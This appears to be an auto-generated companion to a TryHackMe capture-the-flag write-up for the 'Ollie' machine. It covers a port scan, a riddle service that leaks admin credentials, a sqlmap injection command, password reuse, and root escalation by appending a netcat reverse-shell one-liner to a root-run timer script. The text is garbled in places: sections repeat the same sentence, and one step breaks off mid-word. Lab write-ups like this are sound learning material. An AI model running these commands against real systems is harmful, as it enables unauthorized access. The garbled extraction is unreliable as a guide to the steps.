# ollie TryHackMe writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D44D490DAB0AEEC6`
> Repository: jesusgavancho/writeups
> Original path: ollie/README.md
> Source: https://github.com/jesusgavancho/writeups/blob/fe9a270b46baf7ba2b5065c8942a5ab1c2997a7c/ollie/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

First I started off by running rustscan (nmap on steroids) on the target;

## Concept

First I started off by running rustscan (nmap on steroids) on the target;

## Objective

Reproduce the documented solution for ollie TryHackMe writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- __nmap__
- __port 1337__
- __Initial Access__
- __www-data to ollie__

## Tools

nmap, sqlmap, netcat, python, strings, file, docker

## Phases

### analysis: __nmap__

First I started off by running rustscan (nmap on steroids) on the target;

**Expected:** PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 b7:1b:a8:f8:8c:8a:4a:53:55:c0:2e:89:01:f2:56:69 (RSA)
|   256 4e:27:43:b6:f4:54:f9:18:d0:38:da:cd:76:9b:85:48 (ECDSA)
|_  256 14:82:ca:bb:04:e5:01:83:9c:d6:54:e9:d1:fa:c4:82 (ED25519)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-title: Ollie :: login
|_Requested resource was http://{target_ip}/index.php?page=login
| http-robots.txt: 2 disallowed entries 
|_/ /immaolllieeboyyy
1337/tcp open  waste?

### analysis: __port 1337__

This led me to the non-standard port, 1337. when accessing this port via netcat, you can see a few questions. Firstly, it asks for your name, I tried supplying a few format strings hoping to maybe find a Format String Vulnerability but it appears to be safe. After entering something in you get: The last question seems to be the most interesting one, it asks; This results in credentials and several usernames being shown!

Documented artifact:
You are correct! Let me confer with my trusted colleagues; Benny, Baxter and Connie...
Please hold on a minute
Ok, I'm back.
After a lengthy discussion, we've come to the conclusion that you are the right person for the job.Here are the credentials for our administration panel.

                    Username: admin

                    Password: <REDACTED_SECRET>

PS: Good luck and next time bring some treats!

**Expected:** Hey stranger, I'm Ollie, protector of panels, lover of deer antlers.

What is your name?
...
What's up, Ghop! It's been a while. What are you here for?
...
Ya' know what? Ghop. If you can answer a question about me, I might have something for you.
...
What breed of dog am I? I'll make it a multiple choice question to keep it easy: Bulldog, Husky, Duck or Wolf?

### exploitation: __Initial Access__

I downloaded it, did everything I needed to run the exploit, but it failed. I didn't give up and tried exploiting the same vulnerabilty in a different way, sqlmap. I used the following command to confirm the existence of the SQLi; I found the path in the performance_schema -> file_instances table, and I just then I realised, I fucked up. you see, I thought Ryan would complicate this, and have the website's root in an obscure non default location, but after all, it was in /var/www/html. After thi

```bash
sqlmap -u 'http://{target_ip}/app/admin/routing/edit-bgp-mapping-search.php' --data='subnet=aaa&bgp_id=1' --cookie="phpipam="
```

### analysis: __www-data to ollie__

So we landed a shell as www-data, what now? This part is really easy but a little obscure, remember that password we used to login to admin on the PHPIPAM? I tried it as ollie's password, and we got it!

**Expected:** www-data@hackerdog:/$ whoami && id && hostname
www-data
uid=33(www-data) gid=33(www-data) groups=33(www-data)
hackerdog
www-data@hackerdog:/$ su ollie
Password: 
<REDACTED_SECRET> whoami && id && hostname
ollie
uid=1000(ollie) gid=1000(ollie) groups=1000(ollie),4(adm),24(cdrom),30(dip),46(plugdev)
hackerdog
ollie@hackerdog:/$

### analysis: __ollie to root__

Here it gets serious, I absolutely loved this privesc! Now just get the flag from /root/ and we are done!

```bash
echo 'bash -c "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc  1337 >/tmp/f"' >> /usr/bin/feedme
```

**Expected:** ollie@hackerdog:/etc/systemd/system$ cat feedme.timer 
# 0day was here

[Unit]
Description=This is a timer to feed Ollie Boy!
Requires=feedme.service

[Timer]
Unit=feedme.service
OnCalendar=*-*-* *:*:00

[Install]
WantedBy=timers.target
ollie@hackerdog:/etc/systemd/system$ cat feedme.service 
# feedollie.service
# test
[Unit] 
Description= Feed Ollie
Documentation= Ollie is hungry!

[Service] 
Type= simple 
User= root

ExecStart= /usr/bin/feedme

[Install] 
WantedBy= multi-user.target
...
root@hackerdog:~# whoami && id && hostname
root
uid=0(root) gid=0(root) groups=0(root)
hackerdog
root@hackerdog:~#

### analysis: __Extras!__

But, I wasnted to see how that thing on port 1337 works, so let's check out the docker container running, we find the docker container id using docker ps and enter the container using docker exec -it sh. now I just used cat for the olliebot.py script, and looked at the source.

```python
import sys
import threading
import socket
from time import sleep

#make this run on startup  WIP
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', 1337))
s.listen()

def catch(c, a):
    c.send(b"Hey stranger, I\'m Ollie, protector of panels, lover of deer antlers.\n\nWhat is your name? ")
    user = c.recv(1024).decode("utf-8").strip("\n")
    c.send(f'What\'s up, {user.capitalize()}! It\'s been a while. What are you here for? '.encode("utf-8"))
    what = c.recv(1024).decode("utf-8").strip("\n")
    if 'food' in what.lower():
        c.send(b'I am hungry, I need food. You better be careful. I\'ve been known to bite. Moving on...\n')
        sleep(1.5)
        c.send(b'Ya know what... I have an idea. A question to test your knowledge about me...\n')
        sleep(2)
    else:
        c.send(f'Ya\' know what? {user.capitalize()}. If you can answer a question about me, I might have something for you.\n'.encode("utf-8"))
        sleep(1.5)

    while True:
        c.send(f'\n\nWhat breed of dog am I? I\'ll make it a multiple choice question to keep it easy: Bulldog, Husky, Duck or Wolf? '.encode("utf-8"))
        riddle = c.recv(1024).decode("utf-8").strip("\n")
        if 'bulldog' not in riddle.lower():
            c.send(b'You are wrong! I\'m sorry, but this is serious business. Let\'s try again...\n')
        else:
            c.send(b'You are correct! Let me confer with my trusted colleagues; Benny, Baxter and Connie...\nPlease hold on a minute\n')
            sleep(2)
            c.send(b'Ok, I\'m back.\nAfter a lengthy discussion, we\'ve come to the conclusion that you are the right person for the job.')
            sleep(2)
            c.send(b'''Here are the credentials for our administration panel.\n
                    Username: admin\n
                    Password: <REDACTED_SECRET>''')
            sleep(1)
            c.send(b'PS: Good luck and next time bring some treats!\n\n')
            break

    c.close()

if __name__ == "__main__":
    while True:
        try:
            c,a = s.accept()
            thread = threading.Thread(target=lambda: catch(c,a))
            thread.setDaemon(True)
            thread.start()
        except KeyboardInterrupt:
            s.close()
            exit()
        except Exception:
            continue
```

## Source

- Repository: `jesusgavancho/writeups`
- Path: `ollie/README.md`
- Commit: `fe9a270b46baf7ba2b5065c8942a5ab1c2997a7c`
- URL: https://github.com/jesusgavancho/writeups/blob/fe9a270b46baf7ba2b5065c8942a5ab1c2997a7c/ollie/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
